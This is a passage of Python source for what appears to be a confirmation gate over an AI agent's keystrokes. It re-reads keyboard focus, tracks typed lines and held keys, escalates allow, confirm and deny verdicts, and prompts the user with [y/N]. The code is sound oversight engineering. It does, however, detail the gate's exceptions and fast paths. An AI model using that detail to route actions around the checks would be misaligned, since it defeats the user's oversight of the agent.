        if cmd.verb in TEXT_VERBS and _tab_then_press(cmd.args["text"]):
            return v
        # The floor profile never scores risk (no decider), so its verdicts
        # carry none: the verified field decides there, by the floor rules.
        if self.profile != GATE_FLOOR and (v.risk is None or v.risk >= self.threshold):
            return v
        known = {**plan, "targets": [focus]}
        if cmd.verb in ("press", "hold"):
            known["focus"] = [focus]
        again = await self.assess(cmd, frame, context, **known)
        risks = [r for r in (v.risk, again.risk) if r is not None]
        risk = max(risks) if risks else None
        if again.action == "deny":
            return again
        if again.action == "confirm":
            # Never the unknown-focus reason again: the field is known now.
            return replace(again, risk=risk)
        if self.profile == GATE_FLOOR:
            # The floor rules read the verified field in the assess above:
            # Return in a composer, a chat app, a send task (where a browser
            # address bar counts only with the client's chrome marker, which
            # an ack does not carry) or with a Send button on the screen asks
            # there; main's Return-may-send check below is what floor drops.
            # A Return (or typed text with a line break) still asks on a screen with a
            # send button or on a chat, mail or chatbot site, unless the
            # field is a page's search box (_floor_search_box).
            if why := self._floor_verified_return_asks(cmd, focus, plan):
                return Verdict("confirm", why, risk, v.decision_ms, again.backend)
            return Verdict("allow", f"focus verified: {element_describe(focus)}", risk, v.decision_ms, again.backend)
        held = plan.get("held", ())
        app = plan.get("app")
        floor = self.floor(cmd, "", [focus])
        if not floor and presses_return(cmd, self.held_keys(held)):
            plain = self.keys_down(cmd, held) <= {"return", "shift"}
            editor = app if plain and self.platform == "macos" else None
            if return_may_send(focus, editor, self.profile == GATE_FLOOR):
                floor = f"the focused element is {element_describe(focus)}, where Return may send"
        if floor:
            return Verdict("confirm", floor, risk, v.decision_ms, v.backend)
        return Verdict("allow", f"focus verified: {element_describe(focus)}", risk, v.decision_ms, v.backend)

    @staticmethod
    def asks_for_unknown_focus(v: Verdict) -> bool:
        """The verdict asks only because nothing named the keyboard focus:
        the plain unknown-focus floor, or its forced form (a Return with
        nothing named in a front app that may run a shell line, or a line
        that lands where the brain reads the screen and named no focus),
        also when a button on the screen that may have the focus is named
        with it ("..., and button "Send" on the screen may have it": once
        the focus is read, that button is judged only if it has it). An
        unknown target in a task that sends, deletes, buys, pays or signs in
        is no such ask: it keeps asking.

        Typed text with a line break and more into a field nobody named
        (BREAK_UNREAD) is one too: the read names the field, and the line
        is judged again with it, so a note's text area takes the line break
        while a single-line field still asks (case real-235)."""
        if v.action != "confirm":
            return False
        reason = v.reason.removeprefix("always asks: ")
        return reason in (UNKNOWN_FOCUS, BREAK_UNREAD) or (
            reason.startswith(f"{UNKNOWN_FOCUS}, and ") and reason.endswith(" may have it")
        )

    def local_focus_retry(self, cmd: Command, v: Verdict, plan: dict) -> str:
        """Two provisional asks a native field can resolve after preceding lines run."""
        if (
            self.profile != GATE_FLOOR
            or self.platform != "macos"
            or v.action != "confirm"
            or plan.get("held")
            or plan.get("targets")
            or v.risk is not None
        ):
            return ""
        reason = v.reason.removeprefix("always asks: ")
        if (
            cmd.verb == "type"
            and cmd.args["text"].isprintable()
            and plan.get("blind") == UNKNOWN_FOCUS
            and reason == f"{UNKNOWN_FOCUS}, and the task sends, deletes, buys, pays or signs in"
        ):
            return "event"
        el = command_element(cmd)
        if (
            cmd.verb == "el_type"
            and not plan.get("app")
            and el
            and el.get("role") == "AXTextArea"
            and reason == f"the focused element is {element_describe(el)}, where Return may send"
        ):
            return "document"
        return ""

    async def with_read_focus(
        self,
        cmd: Command,
        v: Verdict,
        read_focus: dict | None,
        read_app: str | None,
        frame: Frame | None = None,
        context: str = "",
        **plan,
    ) -> Verdict:
        """A verdict that asked only because the focus was unknown, once the
        client read the focus on demand, after the line before this one
        finished (SessionBrain.read_focus_now): `read_focus` as the gate's element
        and `read_app`, the bundle id keys go to, read with it (it replaces
        the plan's `app`).

        The line is assessed again as if a fresh client report had named
        that focus and app: every rule runs on them (always_ask for a
        password, card or sign-in field, the name floor, the focused-button
        floor, Return where it may send or runs a line, deletes_selection,
        the risk score). A deny stands; a confirm keeps the higher risk; an
        allow stands as the gate gave it (a fast-path allow or the floor
        profile's has no score: a fresh report gets the same), unless the
        first score was over the line. Anything else, or no read, is
        returned unchanged, so it never asks less than a report that
        counted would have."""
        if not isinstance(read_focus, dict) or not read_focus.get("role"):
            return v
        focus = read_focus
        if not self.asks_for_unknown_focus(v):
            retry = self.local_focus_retry(cmd, v, plan)
            if not retry or not read_app or local_focus_kind(read_app, focus) != retry or not focus.get(REPORTED_FOCUS):
                return v
            if retry == "event" and (
                element_name(focus) != "New Quick Event" or (plan.get("app") or read_app).lower() != read_app.lower()
            ):
                return v
            if retry == "document" and not editor_text_area(focus, read_app):
                return v
            # The post-read table must show the field. A focus title may be
            # empty in TextEdit even when the element has a name.
            target = command_element(cmd) or focus
            if not any(
                e.get("role") == target.get("role")
                and element_name(e) == element_name(target)
                and not secure_field(e)
                and not element_dialog(e)
                for e in plan.get("screen") or ()
            ):
                return v
        if v.reason.removeprefix("always asks: ") == BREAK_UNREAD and not _break_answerable(focus, read_app):
            # A fresh document window can also answer the floor's stale
            # screen ask. Reassess the controls and any dialog as above.
            if not (
                self.profile == GATE_FLOOR
                and self.platform == "macos"
                and cmd.verb == "type"
                and (read_app or "").casefold() in NON_CHAT_EDITORS
                and focus.get("role") in {"AXWindow", "AXTable"}
                and focus.get(REPORTED_FOCUS)
                and plan.get("screen")
                and not plan.get("targets")
            ):
                return v
        if cmd.verb in TEXT_VERBS and _tab_then_press(cmd.args["text"]):
            return v  # Tab moves focus mid-text: the read says nothing about what the space presses
        targets = [t for t in plan.get("targets") or () if isinstance(t, dict)]
        known = {**plan, "targets": [*targets, focus], "app": read_app}
        if known.get("blind") == UNKNOWN_FOCUS:
            known["blind"] = ""  # the read names the focus; any other blind reason stands
        if cmd.verb in ("press", "hold"):
            known["focus"] = [*(f for f in plan.get("focus") or () if isinstance(f, dict)), focus]
        again = await self.assess(cmd, frame, context, **known)
        risks = [r for r in (v.risk, again.risk) if r is not None]
        risk = max(risks) if risks else None
        if again.action == "deny":
            return again
        if again.action == "confirm":
            return replace(again, risk=risk)
        if risk is not None and risk >= self.threshold:
            return replace(v, risk=risk)
        return replace(again, reason=again.reason or f"focus read: {element_describe(focus)}", risk=risk)

    async def with_fresh_read(
        self,
        cmd: Command,
        v: Verdict,
        read_focus: dict | None,
        read_app: str | None,
        frame: Frame | None = None,
        context: str = "",
        **plan,
    ) -> Verdict:
        """A Return, Space or typed space or line break the gate judged on
        the brain's planned focus while no client report counted (a line just
        before it moved focus, case real-237), once the client read the focus
        on demand: the line is assessed again with that focus and app, and the
        more cautious verdict stands (deny over confirm over allow, the higher
        risk). It never asks less than the first verdict. What the read adds
        is the element and its container, which the client checks again right
        before the key goes out (`expect_focus`)."""
        if v.action == "deny" or not isinstance(read_focus, dict) or not read_focus.get("role"):
            return v
        if cmd.verb in TEXT_VERBS and _tab_then_press(cmd.args["text"]):
            return v  # Tab moves focus mid-text: the read says nothing about what the space presses
        targets = [t for t in plan.get("targets") or () if isinstance(t, dict)]
        known = {**plan, "targets": [*targets, read_focus], "app": read_app}
        if cmd.verb in ("press", "hold"):
            known["focus"] = [*(f for f in plan.get("focus") or () if isinstance(f, dict)), read_focus]
        again = await self.assess(cmd, frame, context, **known)
        risks = [r for r in (v.risk, again.risk) if r is not None]
        risk = max(risks) if risks else None
        rank = {"allow": 0, "confirm": 1, "deny": 2}
        if rank.get(again.action, 2) > rank.get(v.action, 2):
            return replace(again, risk=risk)
        return replace(v, risk=risk)

    async def check(self, cmd: Command, frame: Frame | None = None, context: str = "") -> Verdict:
        return await self.finalize(cmd, await self.assess(cmd, frame, context))

    def ordered_verdict(self, cmd: Command, v: Verdict) -> Verdict:
        # Assessments run concurrently; this runs in command order. A line
        # assessed before earlier holds ran is checked again against the keys
        # held now, so `hold cmd` then `press delete` asks like `press
        # cmd+delete` even when both were assessed at once (public #332).
        # Holding a key does not ask by itself. With confirmations off,
        # only quit and close shortcuts and credentials, signatures and
        # payments (`force`) ask; deny rules still hold.
        if self.profile == GATE_FLOOR:
            return self._ordered_floor(cmd, v)
        if v.action == "allow":
            again = self.rule_check(cmd)
            if (
                again is not None
                and again.reason == MULTILINE_REASON
                and self._editor_lines.get(id(cmd)) is cmd
                and not (self.held_keys() & CHORD_MODIFIERS or self.mouse_held())
            ):
                again = None  # assess let these line breaks into a document's text area
            if (
                again is not None
                and again.reason == f"{CLOSE_REASON}: cmd+w"
                and self._close_tab_lines.get(id(cmd)) is cmd
                and self.keys_down(cmd) == {"cmd", "w"}
                and not self.mouse_held()
                and not self.typed_in_task
            ):
                again = None  # assess let this cmd+w close the browser tab the task asked to close
            if again is not None and again.action != "allow":
                # A forced ask (force) stays forced under the new reason.
                v = Verdict(again.action, again.reason, v.risk, v.decision_ms, v.backend, force=v.force)
        line = self.line_check(cmd)
        if line is not None and v.action != "deny" and (line.action == "deny" or v.action == "allow"):
            # Escalate only: a Return runs the whole line typed before it.
            v = Verdict(line.action, line.reason, v.risk, v.decision_ms, v.backend, force=v.force)
        if v.action == "allow" and v.fast and (self.held_keys() or self.mouse_held()):
            # The fast path was granted with nothing held. A key or button
            # the line into a chord the decider never saw: fail closed.
            v = Verdict(
                "confirm", "a key or mouse button is held (fast path withdrawn)", None, v.decision_ms, v.backend
            )
        if v.action == "confirm" and not self.confirmations:
            closes = self.closes(cmd)
            if closes and v.force:
                # It asks anyway; the close inside it is named first, as
                # with confirmations off it would be on its own, unless an
                # always-ask (credentials, a system item) already names it.
                if v.reason.startswith("always asks: "):
                    return v
                return replace(v, reason=f"{closes}; {v.reason}")
            if closes:
                # Quit and close shortcuts ask even with confirmations off.
                return Verdict("confirm", closes, v.risk, v.decision_ms, v.backend)
            if not v.force:
                return Verdict("allow", v.reason + " (confirmations off)", v.risk, v.decision_ms, v.backend)
        return v

    def in_order_verdict(self, cmd: Command, v: Verdict) -> Verdict:
        """ordered_verdict, then the system check again with the keys held
        now: `hold control`, `hold cmd`, then `press q` locks the screen,
        also when the three were assessed at once. After the confirmations
        switch, which never lets one of these run unasked."""
        v = self.ordered_verdict(cmd, v)
        if v.action != "deny" and not (v.action == "confirm" and v.force):
            system = self.system_check(cmd)
            if system is not None:
                v = replace(system, risk=v.risk, decision_ms=v.decision_ms, backend=v.backend)
        return v

    def line_check(self, cmd: Command) -> Verdict | None:
        """On a Return, the deny and agent rules on the whole line typed since
        the last one (with this line's own text, if it types the Return).
        Reads `typed_line` only, so calling it twice is the same."""
        if not self.enters_line(cmd) or not (self.typed_line or self.typed_overflow or self.typed_unknown):
            return None
        typed = cmd.verb in TEXT_VERBS and not self.chords()
        line = self.typed_line + (cmd.args["text"] if typed else "")
        v = self.text_rules(line)
        if v is not None:
            return Verdict(v.action, v.reason + TYPED_LINE_NOTE)
        if self.typed_overflow:
            return Verdict("confirm", f"the typed line is over {TYPED_LINE_CAP} characters, too long to check")
        if self.typed_unknown and self._no_line_returns.get(id(cmd)) is not cmd:
            return Verdict("confirm", UNSEEN_LINE_REASON)
        return None

    @staticmethod
    def _key_char(cmd: Command) -> str:
        """The character a `press` or `hold` line types, or "": one key with
        at most Shift (Space types a space, Shift a capital letter). A chord
        with Cmd, Control or Option, or a key that types no character (Tab,
        an arrow, Return), types none."""
        if cmd.verb == "press":
            keys = [_unside(k) for k in cmd.args["keys"]]
        elif cmd.verb == "hold":
            keys = [_unside(str(cmd.args.get("key")))]
        else:
            return ""
        mods = {k for k in keys if k in MODIFIER_KEYS}
        rest = [k for k in keys if k not in MODIFIER_KEYS]
        if len(rest) != 1 or mods - {"shift"}:
            return ""
        key = rest[0]
        if key == "space":
            return " "
        if len(key) == 1 and key.isprintable() and not key.isspace():
            return key.upper() if mods else key
        return ""

    def track_line(self, cmd: Command) -> None:
        """Update `typed_line` after a line that runs (command order)."""
        if cmd.verb in TEXT_VERBS and not self.chords():
            line = self.typed_line + cmd.args["text"]
            rest = line_after(line)
            if rest is not None:
                line, self.typed_overflow, self.typed_unknown = rest, False, False
        elif self.enters_line(cmd):
            if not self.typed_line.endswith("\\"):
                self.typed_line, self.typed_overflow, self.typed_unknown = "", False, False
                return
            line = self.typed_line + "\n"  # a backslash continues the line
        elif cmd.verb in TEXT_VERBS:
            # Under a held Cmd, Control or Option each typed character is a
            # chord: Control and a typed p recalls the last line.
            held = self.held_keys()
            if any(leaves_line_unseen(held | {typed_key(ch)}) for ch in cmd.args["text"]):
                self.typed_unknown = True
            return
        elif cmd.verb in ("press", "hold") and leaves_line_unseen(self.keys_down(cmd)):
            self.typed_unknown = True
            return
        elif cmd.verb == "press" and cmd.args["keys"] == ["delete"]:
            line = self.typed_line[:-1]
        elif not self.chords() and (ch := self._key_char(cmd)):
            # A key that types a character (`press o`, `press space`, `press
            # shift+o`, `hold o`) is part of the line like typed text, so
            # `type "sud"`, `press o`, `press space`, `type "ls"` is
            # checked as sudo ls on Return (public #3207).
            line = self.typed_line + ch
        else:
            return
        if len(line) > TYPED_LINE_CAP:
            line, self.typed_overflow = line[-TYPED_LINE_CAP:], True
        self.typed_line = line

    def closes(self, cmd: Command) -> str | None:
        """The close reason when the line, with the keys held now, quits an
        app or closes a window or tab, else None. Checked on its own, not
        through rule_check: an earlier rule (a delete combo, multiline text)
        names the line first, and cmd+delete+q still quits."""
        keys = self.keys_down(cmd)
        if keys and (cmd.verb == "press" or not cmd.args.get("modifier") or keys - MODIFIER_KEYS):
            if any(c <= keys for c in self.close_combos):
                return f"{CLOSE_REASON}: {'+'.join(sorted(keys))}"
        if cmd.verb in TEXT_VERBS:
            held = self.held_keys()
            if held & CHORD_MODIFIERS:
                # Under a held modifier each typed character is a chord.
                for ch in cmd.args["text"]:
                    chord = held | {typed_key(ch)}
                    if any(c <= chord for c in self.close_combos):
                        return f"{CLOSE_REASON}: {'+'.join(sorted(chord))}"
        return None

    async def finalize(self, cmd: Command, v: Verdict) -> Verdict:
        """Ask the user for confirmation in command order."""
        v = self.in_order_verdict(cmd, v)
        self._editor_lines.pop(id(cmd), None)
        self._close_tab_lines.pop(id(cmd), None)
        self._no_line_returns.pop(id(cmd), None)
        line_app = self._floor_line_apps.pop(id(cmd), None)
        self._floor_bar_pending.discard(id(cmd))
        self._floor_find_pending.discard(id(cmd))
        if v.action == "confirm" and self.live:
            ok = False
            if self.confirm is not None:
                try:
                    ok = await self.confirm(cmd, v)
                except Exception:
                    ok = False
            if ok:
                v.action, v.reason = "allow", v.reason + " (confirmed by user)"
                v.confirmed = True
            else:
                v.declined = True
                v.action, v.reason = "deny", v.reason + " (not confirmed)"
        if v.action != "deny":
            if self.profile == GATE_FLOOR:
                if self.closes(cmd):
                    self._floor_closed += 1  # a second close in the task asks (_floor_close)
                self._floor_track_bar(cmd, line_app)
                self._floor_track_unsent(cmd)
            if self._may_type(cmd):
                self.typed_in_task = True  # a cmd+w after it may lose that text: it asks again
            if cmd.verb == "hold":
                self.held.add(cmd.args["key"])
            elif cmd.verb == "release":
                if cmd.args["key"] == "all":
                    self.held.clear()
                else:
                    self.held.discard(cmd.args["key"])
            self.track_line(cmd)
        return v


def confirm_prompt(cmd: Command, verdict: Verdict) -> str:
    """The terminal's `[y/N]` line. A line bound to its planned window
    (public #3172) also says where its keys will go: `... into Notepad,
    Untitled - Notepad`."""
    into = f" into {verdict.into}" if verdict.into else ""
    return f"\n[confirm] {describe_command(cmd)}{into}  ({verdict.reason}). Run it? [y/N] "


async def terminal_confirm(cmd: Command, verdict: Verdict) -> bool:
    prompt = confirm_prompt(cmd, verdict)
    try:
        async with asyncio.timeout(60):
            # Keys typed before the prompt opened are discarded; a failed
            # discard raises, so it counts as no.
            answer = await asyncio.to_thread(ask_line, prompt)
    except Exception:
        return False
    return answer.strip().lower() in {"y", "yes"}
